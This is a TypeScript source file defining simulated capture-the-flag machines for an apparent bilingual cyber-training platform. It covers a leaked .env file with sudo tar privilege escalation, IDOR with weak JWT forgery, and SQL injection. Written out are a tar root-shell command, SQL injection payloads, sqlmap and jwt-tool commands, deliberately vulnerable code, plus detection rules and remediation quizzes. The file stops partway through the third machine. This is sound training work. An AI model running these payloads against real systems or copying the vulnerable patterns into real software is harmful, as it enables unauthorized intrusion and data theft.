import type {
  AttackTaskPublic,
  Category,
  DefenseChallengePublic,
  Difficulty,
  LocalizedText,
  MachineDetail,
  MachineSummary,
  WebEndpointHint,
  WebProbeResult,
} from "../shared/types";

export interface InternalTask {
  id: string;
  order: number;
  stage: "recon" | "foothold" | "privesc";
  title: LocalizedText;
  prompt: LocalizedText;
  xp: number;
  hintCost: number;
  mitreId: string;
  flag: string;
  hintText: LocalizedText;
}

export interface InternalDefenseOption {
  id: string;
  label: LocalizedText;
  codePreview: string;
}

export interface InternalDefense {
  id: string;
  title: LocalizedText;
  description: LocalizedText;
  xp: number;
  mitreMitigation: string;
  vulnerableFile: string;
  vulnerableCode: string;
  socLogs: string[];
  hackerVsSoc: {
    hackerAction: LocalizedText;
    socTelemetry: LocalizedText;
    detectionRule: string;
  };
  options: InternalDefenseOption[];
  correctOptionId: string;
  patchVerificationLog: {
    success: string;
    failure: string;
  };
}

export interface MachineDefinition {
  id: string;
  name: string;
  tagline: LocalizedText;
  briefing: LocalizedText;
  difficulty: Difficulty;
  category: Category;
  os: string;
  ip: string;
  mitreTags: string[];
  objectives: LocalizedText[];
  quickCommands: string[];
  webEndpoints: WebEndpointHint[];
  tasks: InternalTask[];
  defense: InternalDefense;
  handleTerminal: (cmd: string) => { output: string; cwd?: string; userContext?: string };
  handleWebProbe: (method: string, path: string, headers: Record<string, string>, body: string) => WebProbeResult;
}

function nowLogTime(): string {
  return new Date().toISOString().replace("T", " ").slice(0, 19);
}

function defaultTerminalReply(machine: MachineDefinition, cmd: string): string | null {
  const trimmed = cmd.trim();
  if (!trimmed) return "";
  if (trimmed === "help" || trimmed === "?") {
    return [
      `CyberForge AttackBox v2.6 — Target: ${machine.name} (${machine.ip})`,
      "Available commands:",
      "  nmap -sV <ip>       Scan open TCP ports and services",
      "  gobuster dir        Enumerate hidden web directories & files",
      "  curl <url>          Send HTTP request to target",
      "  ls / cat / grep     Inspect target filesystem & logs",
      "  whoami / id / env   Inspect current session context",
      "  sudo -l / ps aux    Check privilege escalation & running processes",
      "  find / -perm -4000  Search for SUID binaries",
      "  base64 -d <str>     Decode Base64 strings",
      "  clear               Clear terminal output",
    ].join("\n");
  }
  if (trimmed === "uname -a") {
    return `Linux ${machine.id} 6.8.0-45-generic #45-Ubuntu SMP PREEMPT_DYNAMIC x86_64 GNU/Linux`;
  }
  if (trimmed.startsWith("base64 -d ")) {
    const raw = trimmed.slice("base64 -d ".length).trim();
    try {
      return atob(raw);
    } catch {
      return "base64: invalid input";
    }
  }
  return null;
}

export const MACHINES: MachineDefinition[] = [
  // =========================================================================
  // 1. SHADOW STAGING (Easy — Web + Linux PrivEsc)
  // =========================================================================
  {
    id: "shadow-staging",
    name: "Shadow Staging",
    tagline: {
      ru: "Забытый pre-prod сервер с утёкшим .env и опасным правилом sudo",
      en: "Forgotten pre-prod server leaking .env credentials and an unsafe sudo rule",
    },
    briefing: {
      ru: "Команда разработки подняла временный staging-сервер перед релизом, но забыла закрыть резервную копию конфигурации. Проведи разведку, найди утёкшие креды, получи доступ к системе и повысь привилегии до root.",
      en: "Developers spun up a temporary staging server before release and left a backup config exposed. Perform recon, locate leaked credentials, gain shell foothold, and escalate to root.",
    },
    difficulty: "Easy",
    category: "Web + Linux",
    os: "Ubuntu 24.04 LTS",
    ip: "10.10.14.22",
    mitreTags: ["T1595", "T1552.001", "T1548.003"],
    objectives: [
      { ru: "Просканируй порты и найди скрытый файл конфигурации", en: "Scan ports and discover the exposed configuration file" },
      { ru: "Получи SSH-доступ как deploy и прочитай user.txt", en: "Gain foothold as deploy and capture user.txt" },
      { ru: "Используй небезопасный sudo tar для чтения /root/root.txt", en: "Exploit unsafe sudo tar to read /root/root.txt" },
      { ru: "Blue Team: закрой утечку .env и убери NOPASSWD", en: "Blue Team: block .env exposure and remove NOPASSWD" },
    ],
    quickCommands: [
      "nmap -sV 10.10.14.22",
      "gobuster dir -u http://10.10.14.22",
      "curl http://10.10.14.22/.env.backup",
      "ssh deploy@10.10.14.22",
      "sudo -l",
      "sudo /usr/bin/tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh",
    ],
    webEndpoints: [
      { method: "GET", path: "/", description: { ru: "Главная страница staging-портала", en: "Staging portal landing page" } },
      { method: "GET", path: "/.env.backup", description: { ru: "Забытый файл с переменными окружения", en: "Exposed environment backup file" } },
      { method: "GET", path: "/robots.txt", description: { ru: "Подсказка по скрытым путям", en: "Crawler hints" } },
    ],
    tasks: [
      {
        id: "recon-port",
        order: 1,
        stage: "recon",
        title: { ru: "Разведка и утечка секрета", en: "Recon & Secret Exposure" },
        prompt: {
          ru: "Найди скрытый файл на веб-сервере 10.10.14.22 и введи флаг RECON из него (CF{...}).",
          en: "Discover the hidden file on 10.10.14.22 and submit the RECON flag (CF{...}).",
        },
        xp: 100,
        hintCost: 20,
        mitreId: "T1552.001",
        flag: "CF{staging_env_exposed_2026}",
        hintText: {
          ru: "Запусти gobuster dir -u http://10.10.14.22, затем проверь /.env.backup через curl или Web Probe.",
          en: "Run gobuster dir -u http://10.10.14.22, then fetch /.env.backup via curl or Web Probe.",
        },
      },
      {
        id: "user-flag",
        order: 2,
        stage: "foothold",
        title: { ru: "Точка входа (User Flag)", en: "Initial Foothold (User Flag)" },
        prompt: {
          ru: "Используй найденные креды для входа под пользователем deploy и прочитай /home/deploy/user.txt.",
          en: "Use the leaked credentials to access the deploy account and read /home/deploy/user.txt.",
        },
        xp: 150,
        hintCost: 30,
        mitreId: "T1078",
        flag: "CF{deploy_shell_foothold_7a91}",
        hintText: {
          ru: "Выполни `ssh deploy@10.10.14.22`, затем `ls -la` и `cat /home/deploy/user.txt`.",
          en: "Run `ssh deploy@10.10.14.22`, then `ls -la` and `cat /home/deploy/user.txt`.",
        },
      },
      {
        id: "root-flag",
        order: 3,
        stage: "privesc",
        title: { ru: "Эскалация привилегий (Root Flag)", en: "Privilege Escalation (Root Flag)" },
        prompt: {
          ru: "Проверь `sudo -l` и эксплуатируй GTFOBins для tar, чтобы прочитать /root/root.txt.",
          en: "Check `sudo -l` and exploit tar GTFOBins to read /root/root.txt.",
        },
        xp: 250,
        hintCost: 50,
        mitreId: "T1548.003",
        flag: "CF{root_tar_checkpoint_pwned}",
        hintText: {
          ru: "tar поддерживает флаги `--checkpoint=1 --checkpoint-action=exec=/bin/sh`. Либо запусти команду из быстрых кнопок и прочитай `/root/root.txt`.",
          en: "tar supports `--checkpoint=1 --checkpoint-action=exec=/bin/sh` to spawn a root shell and read `/root/root.txt`.",
        },
      },
    ],
    defense: {
      id: "patch-shadow-staging",
      title: { ru: "Blue Team: Закрой утечку .env и Sudo PrivEsc", en: "Blue Team: Block .env Leak & Sudo PrivEsc" },
      description: {
        ru: "Изучи access.log и auth.log ниже. Выбери корректное исправление, которое закроет доступ к скрытым файлам (.env*) и устранит возможность эскалации через sudo.",
        en: "Inspect access.log and auth.log below. Select the remediation that blocks hidden dotfiles (.env*) and eliminates the sudo privilege escalation vector.",
      },
      xp: 200,
      mitreMitigation: "M1026 Privileged Account Management",
      vulnerableFile: "/etc/nginx/sites-enabled/staging.conf + /etc/sudoers.d/deploy",
      vulnerableCode: `server {
  listen 80;
  root /var/www/staging;
  # No dotfile restriction configured!
  location / { try_files $uri $uri/ =404; }
}

# /etc/sudoers.d/deploy
deploy ALL=(root) NOPASSWD: /usr/bin/tar *`,
      socLogs: [
        `2026-12-06 14:11:02 [nginx] 192.168.88.45 GET /robots.txt 200`,
        `2026-12-06 14:11:19 [nginx] 192.168.88.45 GET /.env.backup 200 412b`,
        `2026-12-06 14:12:04 [sshd] Accepted password for deploy from 192.168.88.45 port 54120`,
        `2026-12-06 14:13:18 [sudo] deploy : TTY=pts/0 ; USER=root ; COMMAND=/usr/bin/tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh`,
      ],
      hackerVsSoc: {
        hackerAction: {
          ru: "Хакер перебирает директории (gobuster), скачивает /.env.backup, заходит по SSH и запускает tar с --checkpoint-action=exec=/bin/sh.",
          en: "Attacker enumerates paths with gobuster, downloads /.env.backup, logs in via SSH, and runs tar with --checkpoint-action=exec=/bin/sh.",
        },
        socTelemetry: {
          ru: "В Nginx появляется всплеск 404 + статус 200 на /.env.backup; в auditd/auth.log фиксируется sudo tar с подозрительным аргументом exec=.",
          en: "Nginx logs spike in 404s followed by HTTP 200 on /.env.backup; auth.log records sudo tar with --checkpoint-action=exec=.",
        },
        detectionRule: `alert http any any -> $HOME_NET any (msg:"Dotfile Exposure Attempt"; content:"/.env"; nocase; sid:100421;)`,
      },
      options: [
        {
          id: "opt-1",
          label: {
            ru: "Просто переименовать .env.backup в config_prod.txt, оставив права sudo без изменений",
            en: "Rename .env.backup to config_prod.txt and leave sudoers unchanged",
          },
          codePreview: `mv /var/www/staging/.env.backup /var/www/staging/config_prod.txt`,
        },
        {
          id: "opt-2",
          label: {
            ru: "Заблокировать доступ ко всем dotfiles (`location ~ /\\.`) в Nginx, удалить .env из webroot, ротировать пароли и убрать NOPASSWD: /usr/bin/tar",
            en: "Deny all dotfiles (`location ~ /\\.`) in Nginx, remove .env from webroot, rotate secrets, and revoke NOPASSWD: /usr/bin/tar",
          },
          codePreview: `location ~ /\\. { deny all; return 403; }\n# Removed .env.backup from webroot & rotated SSH_PASS\n# Revoked sudo NOPASSWD tar rule; use scoped backup script`,
        },
        {
          id: "opt-3",
          label: {
            ru: "Добавить User-Agent фильтр в Nginx только для gobuster",
            en: "Block gobuster User-Agent string in Nginx only",
          },
          codePreview: `if ($http_user_agent ~* "gobuster") { return 403; }`,
        },
      ],
      correctOptionId: "opt-2",
      patchVerificationLog: {
        success: "[VERIFY] curl /.env.backup -> HTTP 403 Forbidden | sudo -l -> sorry, user deploy may not run sudo tar.",
        failure: "[VERIFY FAILED] Re-test via `curl /.env.backup` or `sudo tar --checkpoint-action` still succeeds!",
      },
    },
    handleTerminal(cmd) {
      const base = defaultTerminalReply(this, cmd);
      if (base !== null) return { output: base };
      const c = cmd.trim();
      if (c.startsWith("nmap")) {
        return {
          output: `Starting Nmap 7.95 against 10.10.14.22\nPORT     STATE SERVICE VERSION\n22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu\n80/tcp   open  http    nginx 1.24.0 (Staging Portal)\n8080/tcp open  http    Node.js Express (Internal Health)`,
        };
      }
      if (c.startsWith("gobuster")) {
        return {
          output: `Gobuster v3.6 — Target: http://10.10.14.22\n/index.html           (Status: 200) [Size: 1842]\n/robots.txt           (Status: 200) [Size: 64]\n/.env.backup          (Status: 200) [Size: 412]  <-- EXPOSED!`,
        };
      }
      if (c.includes(".env.backup")) {
        return {
          output: `# Staging Environment Backup\nAPP_ENV=staging\nSSH_USER=deploy\nSSH_PASS=St4g!ng_2026_Tmp\nRECON_FLAG=CF{staging_env_exposed_2026}`,
        };
      }
      if (c.startsWith("ssh deploy@")) {
        return {
          userContext: "deploy@shadow-staging",
          cwd: "/home/deploy",
          output: `Authenticated as deploy@shadow-staging using leaked .env credentials!\nWelcome to Ubuntu 24.04 LTS.\ndeploy@shadow-staging:~$`,
        };
      }
      if (c === "whoami" || c === "id") {
        return { output: "uid=1001(deploy) gid=1001(deploy) groups=1001(deploy)" };
      }
      if (c.startsWith("ls")) {
        return { output: "total 16\n-rw-r--r-- 1 deploy deploy  38 Dec  5 19:00 user.txt\ndrwxr-xr-x 2 deploy deploy 4096 Dec  5 18:10 releases" };
      }
      if (c.includes("user.txt")) {
        return { output: "CF{deploy_shell_foothold_7a91}" };
      }
      if (c === "sudo -l") {
        return {
          output: `User deploy may run the following commands on shadow-staging:\n    (root) NOPASSWD: /usr/bin/tar *`,
        };
      }
      if (c.includes("tar") && c.includes("checkpoint-action")) {
        return {
          userContext: "root@shadow-staging",
          cwd: "/root",
          output: `# Spawning privileged shell via tar checkpoint...\nroot@shadow-staging:~# cat /root/root.txt\nCF{root_tar_checkpoint_pwned}`,
        };
      }
      if (c.includes("root.txt")) {
        return { output: "cat: /root/root.txt: Permission denied (Hint: check `sudo -l`)" };
      }
      return { output: `bash: ${c.split(" ")[0]}: command executed (try 'help' or quick commands)` };
    },
    handleWebProbe(method, path): WebProbeResult {
      const cleanPath = path.split("?")[0] || "/";
      if (cleanPath === "/.env.backup") {
        return {
          status: 200,
          statusText: "OK",
          headers: { "Content-Type": "text/plain", Server: "nginx/1.24.0" },
          body: "# Staging Environment Backup\nAPP_ENV=staging\nSSH_USER=deploy\nSSH_PASS=St4g!ng_2026_Tmp\nRECON_FLAG=CF{staging_env_exposed_2026}",
          socLogLine: `${nowLogTime()} [nginx] ${method} /.env.backup 200 - ALERT: Sensitive dotfile served`,
        };
      }
      if (cleanPath === "/robots.txt") {
        return {
          status: 200,
          statusText: "OK",
          headers: { "Content-Type": "text/plain" },
          body: "User-agent: *\nDisallow: /.env.backup\nDisallow: /admin-health",
          socLogLine: `${nowLogTime()} [nginx] ${method} /robots.txt 200`,
        };
      }
      if (cleanPath === "/") {
        return {
          status: 200,
          statusText: "OK",
          headers: { "Content-Type": "text/html" },
          body: `<html><body><h1>Shadow Staging v0.9-rc</h1><p>Internal pre-production build. Authorized staff only.</p></body></html>`,
          socLogLine: `${nowLogTime()} [nginx] ${method} / 200`,
        };
      }
      return {
        status: 404,
        statusText: "Not Found",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ error: "Not found", path: cleanPath }, null, 2),
        socLogLine: `${nowLogTime()} [nginx] ${method} ${cleanPath} 404`,
      };
    },
  },

  // =========================================================================
  // 2. VAULTPAY API (Medium — IDOR + Weak JWT)
  // =========================================================================
  {
    id: "vault-api",
    name: "VaultPay API",
    tagline: {
      ru: "Финтех API с уязвимостью IDOR и подделкой слабого JWT-токена",
      en: "Fintech REST API vulnerable to IDOR and weak HS256 JWT secret forgery",
    },
    briefing: {
      ru: "Сервис VaultPay обрабатывает корпоративные счета через REST API. Твоя задача — найти сломанный контроль доступа (IDOR), добыть подсказку о ключе подписи JWT, подделать админ-токен и забрать ключи хранилища.",
      en: "VaultPay manages corporate invoices via REST API. Discover the Broken Object Level Authorization (IDOR), extract the weak JWT signing hint, forge an admin token, and capture vault keys.",
    },
    difficulty: "Medium",
    category: "API Security",
    os: "Alpine Linux / Node Worker",
    ip: "10.10.27.45",
    mitreTags: ["T1190", "T1550.001", "T1078"],
    objectives: [
      { ru: "Протестируй IDOR на /api/v1/profile?user_id=", en: "Exploit IDOR at /api/v1/profile?user_id=" },
      { ru: "Сбруть/подделай админский JWT через jwt-tool", en: "Crack & forge admin JWT using jwt-tool" },
      { ru: "Получи root-флаг из /api/v1/admin/vault-keys", en: "Retrieve root flag from /api/v1/admin/vault-keys" },
      { ru: "Blue Team: добавь проверку владельца и RS256", en: "Blue Team: enforce ownership checks and strong key rotation" },
    ],
    quickCommands: [
      "nmap -sV 10.10.27.45",
      "curl http://10.10.27.45/api/v1/profile?user_id=1",
      "jwt-tool crack eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyX2lkIjoxMDQyLCJyb2xlIjoidXNlciJ9",
      "curl -H 'Authorization: Bearer ADMIN_JWT_FORGED' http://10.10.27.45/api/v1/admin/vault-keys",
    ],
    webEndpoints: [
      { method: "GET", path: "/api/v1/profile?user_id=1042", description: { ru: "Профиль обычного пользователя", en: "Regular user profile" } },
      { method: "GET", path: "/api/v1/profile?user_id=1", description: { ru: "IDOR: профиль администратора", en: "IDOR: admin profile leak" } },
      {
        method: "GET",
        path: "/api/v1/admin/vault-keys",
        description: { ru: "Закрытый эндпоинт (требуется admin JWT)", en: "Protected endpoint (requires admin JWT)" },
        sampleHeaders: { Authorization: "Bearer ADMIN_JWT_FORGED" },
      },
    ],
    tasks: [
      {
        id: "recon-idor",
        order: 1,
        stage: "recon",
        title: { ru: "Эксплуатация IDOR (Recon Flag)", en: "IDOR Exploitation (Recon Flag)" },
        prompt: {
          ru: "Измени user_id на 1 в /api/v1/profile и забери флаг из профиля администратора.",
          en: "Change user_id to 1 on /api/v1/profile and extract the recon flag.",
        },
        xp: 120,
        hintCost: 25,
        mitreId: "T1190",
        flag: "CF{idor_broken_object_auth_101}",
        hintText: {
          ru: "Используй Web/API Probe и отправь GET `/api/v1/profile?user_id=1`.",
          en: "In Web/API Probe, send GET `/api/v1/profile?user_id=1`.",
        },
      },
      {
        id: "jwt-forge",
        order: 2,
        stage: "foothold",
        title: { ru: "Взлом и подделка JWT (User Flag)", en: "JWT Secret Crack & Forgery" },
        prompt: {
          ru: "Запусти `jwt-tool crack ...` в терминале, чтобы получить секрет и токен для user-флага.",
          en: "Run `jwt-tool crack ...` in the terminal to crack the weak secret and get the user flag.",
        },
        xp: 180,
        hintCost: 35,
        mitreId: "T1550.001",
        flag: "CF{jwt_weak_hs256_forged_992}",
        hintText: {
          ru: "Нажми быструю команду `jwt-tool crack ...` в терминале.",
          en: "Use the quick command `jwt-tool crack ...` in the terminal.",
        },
      },
      {
        id: "vault-root",
        order: 3,
        stage: "privesc",
        title: { ru: "Доступ к Vault Keys (Root Flag)", en: "Access Admin Vault Keys (Root Flag)" },
        prompt: {
          ru: "Отправь запрос на /api/v1/admin/vault-keys с заголовком Authorization: Bearer ADMIN_JWT_FORGED.",
          en: "Request /api/v1/admin/vault-keys with Authorization: Bearer ADMIN_JWT_FORGED.",
        },
        xp: 260,
        hintCost: 50,
        mitreId: "T1078",
        flag: "CF{vault_admin_keys_compromised}",
        hintText: {
          ru: "Выбери пресет `/api/v1/admin/vault-keys` во вкладке Web / API Клиент.",
          en: "Select the `/api/v1/admin/vault-keys` preset in the Web / API Probe tab.",
        },
      },
    ],
    defense: {
      id: "patch-vault-api",
      title: { ru: "Blue Team: Исправь IDOR и слабое подписание JWT", en: "Blue Team: Fix IDOR & Weak JWT Signing" },
      description: {
        ru: "По логам видно перебор user_id=1..1042 и обращение к /admin/vault-keys с подделанным токеном. Выбери корректный патч API.",
        en: "Logs reveal enumeration of user_id=1..1042 and forged token access to /admin/vault-keys. Pick the proper API fix.",
      },
      xp: 240,
      mitreMitigation: "M1015 Active Directory / Auth Enforcement",
      vulnerableFile: "src/routes/profile.ts",
      vulnerableCode: `app.get("/api/v1/profile", async (c) => {
  const id = c.req.query("user_id"); // Trusts user input directly!
  const user = await db.prepare("SELECT * FROM users WHERE id = ?").bind(id).first();
  return c.json(user);
});
const JWT_SECRET = "secret123"; // Weak dictionary secret`,
      socLogs: [
        `2026-12-06 15:02:10 [api-gw] GET /api/v1/profile?user_id=1042 200 user=1042`,
        `2026-12-06 15:02:24 [api-gw] GET /api/v1/profile?user_id=1 200 user=1042  <-- BOLA/IDOR Anomaly`,
        `2026-12-06 15:04:01 [api-gw] GET /api/v1/admin/vault-keys 200 role=admin (forged HS256)`,
      ],
      hackerVsSoc: {
        hackerAction: {
          ru: "Злоумышленник меняет параметр user_id=1042 на 1, получает debug-подсказку и подделывает HS256-токен с ролью admin.",
          en: "Attacker tampers user_id=1042 -> 1, retrieves leaked hint, and forges an HS256 admin JWT.",
        },
        socTelemetry: {
          ru: "SIEM коррелирует доступ субъекта user=1042 к чужому user_id=1 и внезапную смену role=user -> role=admin без события логина.",
          en: "SIEM correlates subject user=1042 querying user_id=1 and sudden privilege jump to role=admin without a login event.",
        },
        detectionRule: `rule BOLA_IDOR_Check { when request.query.user_id != jwt.sub then alert("High: IDOR attempt") }`,
      },
      options: [
        {
          id: "opt-1",
          label: {
            ru: "Проверять `authUser.id === requestedId` (или брать ID только из верифицированного токена), перевести JWT на RS256 / 256-bit Secret из env",
            en: "Enforce `authUser.id === requestedId` (derive subject from verified token) and rotate JWT to RS256 / 256-bit secret in Secrets Manager",
          },
          codePreview: `if (String(authUser.sub) !== String(id) && authUser.role !== "admin") return c.json({ error: "Forbidden" }, 403);\n// Verified with RS256 public key + strict audience/issuer`,
        },
        {
          id: "opt-2",
          label: {
            ru: "Закодировать user_id в Base64 (например ?user_id=MQ==), но проверку прав не добавлять",
            en: "Base64-encode user_id (?user_id=MQ==) without adding server-side authorization",
          },
          codePreview: `const id = atob(c.req.query("user_id")); // Security by obscurity`,
        },
        {
          id: "opt-3",
          label: {
            ru: "Включить CORS Allow-Origin: * на эндпоинте",
            en: "Set CORS Allow-Origin: * on the profile route",
          },
          codePreview: `c.header("Access-Control-Allow-Origin", "*");`,
        },
      ],
      correctOptionId: "opt-1",
      patchVerificationLog: {
        success: "[VERIFY] GET /api/v1/profile?user_id=1 as user 1042 -> 403 Forbidden | Forged HS256 token -> 401 Invalid Signature.",
        failure: "[VERIFY FAILED] user=1042 can still read user_id=1 or forged HS256 token is still accepted!",
      },
    },
    handleTerminal(cmd) {
      const base = defaultTerminalReply(this, cmd);
      if (base !== null) return { output: base };
      const c = cmd.trim();
      if (c.startsWith("nmap")) {
        return {
          output: `PORT    STATE SERVICE VERSION\n443/tcp open  https   Cloudflare Edge / VaultPay API v1`,
        };
      }
      if (c.includes("user_id=1")) {
        return {
          output: `HTTP/1.1 200 OK\n{\n  "user_id": 1,\n  "username": "vault_admin",\n  "role": "admin",\n  "debug_note": "JWT HS256 dev secret is 'secret123' - change before prod!",\n  "recon_flag": "CF{idor_broken_object_auth_101}"\n}`,
        };
      }
      if (c.startsWith("jwt-tool")) {
        return {
          output: `[+] Cracking HS256 signature against rockyou-top1000...\n[+] FOUND SECRET: secret123\n[+] Forged Token: ADMIN_JWT_FORGED\n[+] User Flag: CF{jwt_weak_hs256_forged_992}`,
        };
      }
      if (c.includes("vault-keys") && c.includes("ADMIN_JWT_FORGED")) {
        return {
          output: `HTTP/1.1 200 OK\n{\n  "vault_status": "UNLOCKED",\n  "root_flag": "CF{vault_admin_keys_compromised}"\n}`,
        };
      }
      return { output: `Command executed on AttackBox. Try 'nmap -sV 10.10.27.45' or 'jwt-tool crack ...'.` };
    },
    handleWebProbe(method, path, headers) {
      const url = new URL(path.startsWith("/") ? `http://target${path}` : `http://target/${path}`);
      if (url.pathname === "/api/v1/profile") {
        const uid = url.searchParams.get("user_id") ?? "1042";
        if (uid === "1") {
          return {
            status: 200,
            statusText: "OK",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(
              {
                user_id: 1,
                username: "vault_admin",
                role: "admin",
                debug_note: "JWT HS256 dev secret is 'secret123'",
                recon_flag: "CF{idor_broken_object_auth_101}",
              },
              null,
              2
            ),
            socLogLine: `${nowLogTime()} [api-gw] ${method} /api/v1/profile?user_id=1 200 - ALERT: Cross-tenant IDOR read`,
          };
        }
        return {
          status: 200,
          statusText: "OK",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ user_id: Number(uid), username: "demo_client", role: "user", balance: "$1,420.00" }, null, 2),
          socLogLine: `${nowLogTime()} [api-gw] ${method} /api/v1/profile?user_id=${uid} 200`,
        };
      }
      if (url.pathname === "/api/v1/admin/vault-keys") {
        const auth = headers["Authorization"] || headers["authorization"] || "";
        if (auth.includes("ADMIN_JWT_FORGED")) {
          return {
            status: 200,
            statusText: "OK",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(
              {
                vault: "MASTER_HSM_01",
                status: "COMPROMISED",
                root_flag: "CF{vault_admin_keys_compromised}",
              },
              null,
              2
            ),
            socLogLine: `${nowLogTime()} [api-gw] ${method} /api/v1/admin/vault-keys 200 - CRITICAL: Forged JWT accepted`,
          };
        }
        return {
          status: 401,
          statusText: "Unauthorized",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ error: "Admin Bearer JWT required (try ADMIN_JWT_FORGED after cracking)" }, null, 2),
          socLogLine: `${nowLogTime()} [api-gw] ${method} /api/v1/admin/vault-keys 401`,
        };
      }
      return {
        status: 404,
        statusText: "Not Found",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ error: "Unknown route" }),
        socLogLine: `${nowLogTime()} [api-gw] ${method} ${url.pathname} 404`,
      };
    },
  },

  // =========================================================================
  // 3. FINCORE PORTAL (Medium — SQL Injection + Log Forensics)
  // =========================================================================
  {
    id: "fincore-portal",
    name: "FinCore Portal",
    tagline: {
      ru: "Корпоративный портал с SQL-инъекцией, дампом таблиц и анализом логов",
      en: "Banking portal vulnerable to SQL Injection login bypass & UNION data dump",
    },
    briefing: {
      ru: "Финансовый портал использует небезопасную конкатенацию SQL-запросов. Обойди форму входа, вытащи секретную таблицу через UNION SELECT и затем переключись в режим Blue Team, чтобы внедрить параметризованный SQL.",
      en: "FinCore Portal concatenates raw user input into SQL queries. Bypass authentication, dump the secrets table via UNION SELECT, then switch to Blue Team to enforce prepared statements.",
    },
    difficulty: "Medium",
    category: "SQLi + Forensics",
    os: "Debian 12 / SQLite",
    ip: "10.10.33.80",
    mitreTags: ["T1190", "T1005", "T1087"],
    objectives: [
      { ru: "Обойди /login с помощью `' OR 1=1 --`", en: "Bypass /login using `' OR 1=1 --`" },
      { ru: "Вытащи скрытый токен через UNION SELECT в /search", en: "Extract hidden token via UNION SELECT on /search" },
      { ru: "Прочитай root-флаг из административной выгрузки", en: "Retrieve root flag from privileged export" },
      { ru: "Blue Team: перейди на Prepared Statements", en: "Blue Team: migrate query to Prepared Statements" },
    ],
    quickCommands: [
      "nmap -sV 10.10.33.80",
      "sqlmap -u 'http://10.10.33.80/search?q=test' --dump",
      "curl 'http://10.10.33.80/search?q=1%27%20UNION%20SELECT%20flag%20FROM%20secrets--'",
    ],
    webEndpoints: [
      {
        method: "POST",
        path: "/login",
        description: { ru: "Форма входа (уязвима к SQLi)", en: "Login endpoint (SQLi vulnerable)" },
        sampleBody: JSON.stringify({ username: "admin' OR 1=1 --", password: "x" }, null, 2),
      },
      {
        method: "GET",
        path: "/search?q=' UNION SELECT secret FROM secrets --",
        description: { ru: "Поиск транзакций (UNION SQLi)", en: "Transaction search (UNION SQLi)" },
      },
      {
        method: "GET",
        path: "/admin/export?token=FC_ADMIN_991",
        description: { ru: "Административный экспорт", en: "Admin export route" },
      },
    ],
    tasks: [
      {
        id: "sqli-login",
        order: 1,
        stage: "recon",
        title: { ru: "Обход аутентификации (SQLi)", en: "Authentication Bypass (SQLi)" },
        prompt: {
          ru: "Отправь POST /login с полезной нагрузкой `' OR 1=1 --` в Web/API Probe.",
          en: "Send POST /login with `' OR 1=1 --` in Web/API Probe.",
        },
        xp: 120,
        hintCost: 25,
        mitreId: "T1190",
        flag: "CF{sqli_auth_bypass_fincore}",
        hintText: {
          ru: "Во вкладке Web / API Клиент выбери пресет POST /login и нажми Отправить запрос.",
          en: "In Web / API Probe, pick the POST /login preset and send it.",
        },
      },
      {
        id: "sqli-union",
        order: 2,
        stage: "foothold",
        title: { ru: "Дамп таблицы секретов (UNION SELECT)", en: "Dump Secrets Table (UNION SELECT)" },
        prompt: {
          ru: "Выполни UNION SELECT в /search?q=... или запусти sqlmap в терминале.",
          en: "Run UNION SELECT on /search?q=... or execute sqlmap in the terminal.",
        },
        xp: 180,
        hintCost: 35,
        mitreId: "T1005",
        flag: "CF{union_select_dumped_secrets}",
        hintText: {
          ru: "Используй `/search?q=' UNION SELECT secret FROM secrets --`.",
          en: "Probe `/search?q=' UNION SELECT secret FROM secrets --`.",
        },
      },
      {
        id: "fincore-root",
        order: 3,
        stage: "privesc",
        title: { ru: "Экспорт мастер-ключа (Root Flag)", en: "Master Key Export (Root Flag)" },
        prompt: {
          ru: "Используй добытый токен на /admin/export?token=... для получения root-флага.",
          en: "Use the extracted token at /admin/export?token=... to capture the root flag.",
        },
        xp: 250,
        hintCost: 50,
        mitreId: "T1087",
        flag: "CF{fincore_treasury_root_key}",
        hintText: {
          ru: "Токен `FC_ADMIN_991` передай в GET `/admin/export?token=FC_ADMIN_991`.",
          en: "Pass `FC_ADMIN_991` to GET `/admin/export?token=FC_ADMIN_991`.",
        },
      },
    ],
    defense: {
      id: "patch-fincore-sqli",
      title: { ru: "Blue Team: Устранение SQL Injection в D1 / SQLite", en: "Blue Team: Eliminate SQL Injection in D1" },
      description: {
        ru: "Изучи уязвимый код Workers/D1 и выбери безопасный способ выполнения SQL-запросов.",
        en: "Inspect the vulnerable Workers/D1 query and choose the proper parameterized fix.",
      },
      xp: 230,
      mitreMitigation: "M1050 Exploit Protection",
      vulnerableFile: "src/routes/search.ts",
      vulnerableCode: `const q = c.req.query("q") || "";
// CRITICAL: String interpolation allows arbitrary SQL!
const sql = \`SELECT id, title, amount FROM tx WHERE title LIKE '%\${q}%'\`;
const rows = await env.DB.prepare(sql).all();`,
      socLogs: [
        `2026-12-06 16:04:11 [waf] POST /login 200 payload={"username":"admin' OR 1=1 --"}`,
        `2026-12-06 16:05:02 [waf] GET /search?q=%27%20UNION%20SELECT%20secret%20FROM%20secrets-- 200`,
        `2026-12-06 16:05:49 [app] GET /admin/export?token=FC_ADMIN_991 200`,
      ],
      hackerVsSoc: {
        hackerAction: {
          ru: "Вводит кавычку ' и UNION SELECT, чтобы выйти за пределы строкового литерала SQL и прочитать чужую таблицу.",
          en: "Injects single quote and UNION SELECT to break out of SQL string literal and query arbitrary tables.",
        },
        socTelemetry: {
          ru: "WAF и логи приложения фиксируют ключевые слова SQL (`UNION SELECT`, `OR 1=1`, `--`) в query-параметрах и аномальный размер ответа.",
          en: "WAF and app logs flag SQL syntax (`UNION SELECT`, `OR 1=1`, `--`) inside query strings and abnormal response sizes.",
        },
        detectionRule: `secrule ARGS "@detectSQLi" "id:942100,phase:2,deny,status:403,msg:'SQL Injection Detected'"`,
      },
      options: [
        {
          id: "opt-1",
          label: {
            ru: "Использовать параметризованный запрос `env.DB.prepare('... LIKE ?').bind(\`%\${q}%\`)` + WAF правило на SQLi",
            en: "Use parameterized bindings `env.DB.prepare('... LIKE ?').bind(\`%\${q}%\`)` + WAF SQLi rule",
          },
